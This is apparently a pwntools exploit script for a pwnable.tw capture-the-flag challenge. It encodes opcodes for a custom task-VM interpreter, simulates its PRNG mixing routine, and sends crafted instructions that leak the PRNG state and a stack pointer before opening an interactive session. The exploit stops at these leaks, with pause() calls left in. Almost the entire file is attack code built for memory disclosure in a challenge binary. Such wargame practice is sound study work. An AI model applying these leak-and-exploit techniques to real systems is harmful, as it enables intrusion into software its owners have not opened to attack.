from pwn import *

elf = ELF("./pwn")
libc = ELF("./lib/libc.so.6")
context(os=elf.os, arch=elf.arch, log_level="debug")

MASK56 = (1 << 56) - 1

def pack_payload(regA=0, regB=0, imm16=0, imm32=0) -> int:
    # payload56 = [regA:4][regB:4][imm16:16][imm32:32]
    regA &= 0xF
    regB &= 0xF
    imm16 &= 0xFFFF
    imm32 &= 0xFFFFFFFF
    payload = (regA << 52) | (regB << 48) | (imm16 << 32) | imm32
    return payload & MASK56

def pack_insn(opcode: int, regA=0, regB=0, imm16=0, imm32=0) -> int:
    opcode &= 0xFF
    payload = pack_payload(regA, regB, imm16, imm32)
    return ((opcode << 56) | payload) & 0xFFFFFFFFFFFFFFFF

# -------------------
# Opcode constructors
# -------------------

def op00_mem_xchg(regA=0, regB=0, imm16=0, imm32=0) -> int:
    """
    opcode 0x00:
        addr = SP + imm16
        old = *addr
        R[regB] = old
        R[regA] = imm32
        *addr = imm32
        ret = (old << 32) | imm32
    """
    return pack_insn(0x00, regA, regB, imm16, imm32)

def op01_mem_load(regA=0, regB=0, imm16=0, imm32=0) -> int:
    """
    opcode 0x01:
        addr = SP + imm16
        val = *addr
        R[regB] = imm32
        R[regA] = val
        ret = (imm32 << 32) | val
    """
    return pack_insn(0x01, regA, regB, imm16, imm32)

def op02_addmix(regA=0, regB=0, imm16=0, imm32=0) -> int:
    """
    opcode 0x02:  (regA=src, regB=dst)
        k = sub_1327(imm16)
        tmp = imm32 + (k ^ R[regA])
        R[regB] = tmp
        ret = (tmp << 32) | R[regA]
    """
    return pack_insn(0x02, regA, regB, imm16, imm32)

def op03_submix(regA=0, regB=0, imm16=0, imm32=0) -> int:
    """
    opcode 0x03: (regA=src, regB=dst)
        k = sub_1327(imm16)
        tmp = (k ^ R[regA]) - imm32
        R[regB] = tmp
        ret = (tmp << 32) | R[regA]
    """
    return pack_insn(0x03, regA, regB, imm16, imm32)

def op08_push_addmix(regA=0, regB=0, imm16=0, imm32=0) -> int:
    """
    opcode 0x08:
        k = sub_1327(imm16)
        mix = R[regA] ^ R[regB]
        *SP = imm32 + (k ^ mix)
        SP += 4
        ret = *SP
    """
    return pack_insn(0x08, regA, regB, imm16, imm32)

def op09_push_submix(regA=0, regB=0, imm16=0, imm32=0) -> int:
    """
    opcode 0x09:
        k = sub_1327(imm16)
        mix = R[regA] ^ R[regB]
        *SP = (k ^ mix) - imm32
        SP += 4
        ret = *SP
    """
    return pack_insn(0x09, regA, regB, imm16, imm32)

def op0A_pop_addmix(regA=0, regB=0, imm16=0, imm32=0) -> int:
    """
    opcode 0x0A: (regA=src, regB=dst)
        top = *(uint32_t*)SP
        k = sub_1327(imm16)
        tmp = top ^ R[regA]
        R[regB] = imm32 + (k ^ tmp)
        SP -= 4
        ret = R[regB]
    """
    return pack_insn(0x0A, regA, regB, imm16, imm32)

def op0B_pop_submix(regA=0, regB=0, imm16=0, imm32=0) -> int:
    """
    opcode 0x0B: (regA=src, regB=dst)
        top = *(uint32_t*)SP
        k = sub_1327(imm16)
        tmp = top ^ R[regA]
        R[regB] = (k ^ tmp) - imm32
        SP -= 4
        ret = R[regB]
    """
    return pack_insn(0x0B, regA, regB, imm16, imm32)

def op10_gate_xor(regA=0, regB=0, imm16=0, imm32=0) -> int:
    """
    opcode 0x10:
        gate: if gate_key32 == imm32 then:
            operand = SP if regB != 0 else R[regA]
            ret = operand ^ sub_1327(imm16)
    """
    return pack_insn(0x10, regA, regB, imm16, imm32)

def op40_clear_queue(regA=0, regB=0, imm16=0, imm32=0) -> int:
    """
    opcode 0x40:
      gate: if gate_key32 == imm32 then clear task_queue and set capacity=0x80, ret=0 else ret=-2
    """
    return pack_insn(0x40, regA, regB, imm16, imm32)

def op80_hang_trap(regA=0, regB=0, imm16=0, imm32=0) -> int:
    """
    opcode 0x80:
      gate: if key32 == imm32 then while(1) else ret=-2
    """
    return pack_insn(0x80, regA, regB, imm16, imm32)

def sub_1327(prng_state32: int, imm16: int) -> tuple[int, int]:
    """
    Simulate child sub_1327(&imm16).
    prng_state32: current (uint32) prng_state
    imm16: WORD2(payload) (uint16)
    Returns: new_prng_state32 where new_prng_state32
    """
    x = imm16 & 0xFFFF

    y = x ^ (x >> 11)
    y &= 0xFFFFFFFF

    y ^= ((y << 7) & 0x9D2C5680) & 0xFFFFFFFF
    y &= 0xFFFFFFFF

    y ^= ((y << 15) & 0xEFC60000) & 0xFFFFFFFF
    y &= 0xFFFFFFFF

    t = (y ^ (y >> 18)) & 0xFFFFFFFF

    new_prng_state32 = (prng_state32 ^ t) & 0xFFFFFFFF

    return new_prng_state32

# --------------
# IO Interaction
# --------------

def submit_task(insn64: int):
    opcode8, payload56 = (insn64 >> 56) & 0xFF, insn64 & MASK56

    io.sendlineafter(b"> \n", b"1")
    io.sendlineafter(b"$ \n", str(opcode8).encode())
    io.sendline(str(payload56).encode())

def execute_task(n: int):
    io.sendlineafter(b"> \n", b"2")
    io.recvuntil(b"Executing task...\n")

    results = []
    for _ in range(n):
        io.recvuntil(b"Execute result: ")
        line = io.recvline().strip()
        x = int(line) 
        results.append(x)
    return results

def exploit():
    submit_task(op02_addmix(regA=0, regB=1, imm16=0, imm32=0))
    res = execute_task(1)
    prng_state32 = res[0] >> 32
    log.info(f"prng_state32: {hex(prng_state32)}")

    # pause()

    submit_task(op00_mem_xchg(regA=0, regB=1, imm16=0xffff, imm32=0x01008bff))
    res = execute_task(2)
    sp_leak = res[1] & 0xFFFFFFFF
    log.info(f"SP leak: {hex(sp_leak)}")

    pause()

    io.interactive()

if __name__ == "__main__":
    if args.REMOTE:
        io = remote("chall.pwnable.tw", 10204, timeout=10)
    elif args.GDB:
        io = gdb.debug(elf.path)
    else:
        io = process(elf.path)

    exploit()
    
    # b *$rebase(0x1851)